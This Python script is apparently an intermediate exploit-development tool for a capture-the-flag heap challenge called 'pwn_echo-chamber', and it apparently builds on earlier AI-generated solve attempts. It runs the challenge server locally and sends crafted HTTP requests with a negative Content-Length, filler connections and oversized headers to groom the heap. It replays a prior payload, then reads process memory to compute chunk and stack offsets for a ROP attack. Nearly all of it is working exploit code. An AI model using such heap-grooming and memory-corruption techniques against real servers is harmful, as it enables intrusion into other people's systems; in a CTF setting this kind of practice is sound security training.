#!/usr/bin/env python3
from __future__ import annotations

import importlib.util
import os
import signal
import socket
import struct
import subprocess
import sys
import tempfile
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]


def load(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    assert spec and spec.loader
    sys.modules[name] = mod
    spec.loader.exec_module(mod)  # type: ignore[union-attr]
    return mod


p9 = load("p9", ROOT / "solve" / "attempt-gpt-09" / "spirit_pthread_stack_leak.py")
p5 = load("p5", ROOT / "solve" / "attempt-gpt-05" / "stack_unlink_rop_rebuilt.py")

SRC_MARK = b"S52SRC!!"
TRIG_MARK = b"S52TRIG"


def u64(buf: bytes) -> int:
    return struct.unpack("<Q", buf)[0]


def new_source() -> socket.socket:
    s = p9.connect()
    s.sendall(b"POST /S52SRC HTTP/1.1\r\nContent-Length: -1\r\n\r\n" + SRC_MARK)
    return s


def new_filler(i: int) -> socket.socket:
    s = p9.connect()
    s.sendall(f"POST /S52F{i:02d} HTTP/1.1\r\nContent-Length: 1024\r\n\r\nZ".encode())
    return s


def new_trigger(key_len: int, val_len: int) -> socket.socket:
    s = p9.connect()
    key = b"K" * key_len
    val = TRIG_MARK + b"V" * max(0, val_len - len(TRIG_MARK))
    s.sendall(b"GET /S52TRIG HTTP/1.1\r\n" + key + b": " + val + b"\r\n")
    return s


def new_pad() -> socket.socket:
    s = p9.connect()
    # Minimal Header allocation: sizeof(Header)+len("A")+NUL+empty-val-NUL = 0x13
    # -> 0x20 malloc chunk. Omit blank line so it stays allocated.
    s.sendall(b"GET /S52PAD HTTP/1.1\r\nA: \r\n")
    return s


def main() -> int:
    key_len = int(os.environ.get("KEY_LEN", "1"), 0)
    val_len = int(os.environ.get("VAL_LEN", "16"), 0)
    hb = int(os.environ.get("ECHO_HEAP_BASE", "0x55555555a000"), 0)
    handout = ROOT / "handout" / "pwn_echo-chamber"
    with tempfile.TemporaryDirectory(prefix="echo-s52-") as td:
        rd = Path(td)
        p9.write_copy_handout(handout, rd)
        env = os.environ.copy()
        env["GLIBC_TUNABLES"] = p9.TUNABLES
        proc = subprocess.Popen(["./chal"], cwd=rd, env=env, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, start_new_session=True)
        socks: list[socket.socket] = []
        try:
            p9.wait_server(proc)
            p9.prespawn()
            old_source_body = hb + 0x2740
            old_victim_body = old_source_body + p9.SOURCE_TO_VICTIM
            old_source = p9.blocked_post("/SRC23", -1, p9.SRC_MARKER); socks.append(old_source); time.sleep(0.03)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLA{i}", 0x400, b"A")); time.sleep(0.005)
            old_victim = p9.blocked_post("/VICTIM15", p9.VICTIM_LEN, b"V" * p9.VICTIM_PRIME); socks.append(old_victim); time.sleep(0.03)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLB{i}", 0x400, b"B")); time.sleep(0.005)
            old_trigger = p9.two_header_trigger(); socks.append(old_trigger); time.sleep(0.05)
            for i in range(7): socks.append(p9.blocked_post(f"/FILLC{i}", 0x400, b"C")); time.sleep(0.005)
            time.sleep(0.2)
            old_payload = p9.build_payload(old_source_body, old_victim_body)
            old_source.sendall(old_payload[len(p9.SRC_MARKER):]); time.sleep(0.05)
            old_trigger.sendall(b"\r\n")
            p9.recv_until(old_trigger, b"Try Harder.\n", limit=0x1000)
            if proc.poll() is not None:
                raise RuntimeError(proc.stderr.read().decode(errors="replace"))

            src = new_source(); socks.append(src); time.sleep(0.025)
            for i in range(7):
                socks.append(new_filler(i)); time.sleep(0.025)
            if os.environ.get("USE_PAD", "0") != "0":
                pad = new_pad(); socks.append(pad); time.sleep(0.025)
                for i in range(7, 14):
                    socks.append(new_filler(i)); time.sleep(0.025)
            trig = new_trigger(key_len, val_len); socks.append(trig); time.sleep(0.25)

            maps = p5.parse_maps(proc.pid)
            chal_base = p5.base_for(maps, "/chal")
            frames = p5.readn_frames(proc.pid, chal_base)
            src_frame = next(f for f in frames if int(f["length"]) == 0xFFFFFFFF and int(f["nread"]) == len(SRC_MARK))
            saddr = int(src_frame["data"])
            rbp = int(src_frame["rbp"])
            data_slot = int(src_frame["data_slot"])
            hits = p5.find_bytes(proc.pid, TRIG_MARK)
            same = []
            for h in hits:
                mp = p5.mapping_for(maps, h)
                if mp and mp.contains(saddr):
                    same.append(h)
            print(f"source data={saddr:#x} rbp={rbp:#x} data_slot={data_slot:#x}")
            for h in same:
                # Header chunk = marker - (sizeof(Header)+key_len+1+value prefix offset)
                # Since marker starts at value, chunk = marker - (0x10 + key_len + 1).
                chunk = h - (0x20 + key_len + 1)
                span = (chunk + 0x10) - saddr
                required_q = rbp + 0x20 - (span + 1)
                def q(addr: int) -> tuple[int, int]:
                    b = p9.read_mem(proc.pid, addr, 0x10)
                    return u64(b[:8]), u64(b[8:16])
                print(
                    f"trigger marker={h:#x} chunk={chunk:#x} T-S={chunk-saddr:#x} span={span:#x} "
                    f"required_q={required_q:#x} S_hdr={q(saddr-0x10)} T_hdr={q(chunk)} Tnext={q(chunk+0x30)}"
                )
                # Search nearby source stack for exact and unaligned S copies.
                stack_map = p5.mapping_for(maps, rbp)
                if stack_map:
                    blob = p9.read_mem(proc.pid, max(stack_map.start, rbp - 0x400), min(0x1000, stack_map.end - max(stack_map.start, rbp - 0x400)))
                    base = max(stack_map.start, rbp - 0x400)
                    for label, val in [("S", saddr), ("S-0x10", saddr - 0x10)]:
                        copies = []
                        needle = struct.pack("<Q", val)
                        pos = blob.find(needle)
                        while pos >= 0:
                            copies.append(base + pos)
                            pos = blob.find(needle, pos + 1)
                        print(f"  {label} copies near rbp:", ", ".join(f"{x-rbp:+#x}" for x in copies))
            return 0
        finally:
            for s in socks:
                try: s.close()
                except OSError: pass
            if proc.poll() is None:
                try: os.killpg(proc.pid, signal.SIGKILL)
                except ProcessLookupError: pass
                try: proc.wait(timeout=1)
                except subprocess.TimeoutExpired: pass


if __name__ == "__main__":
    raise SystemExit(main())
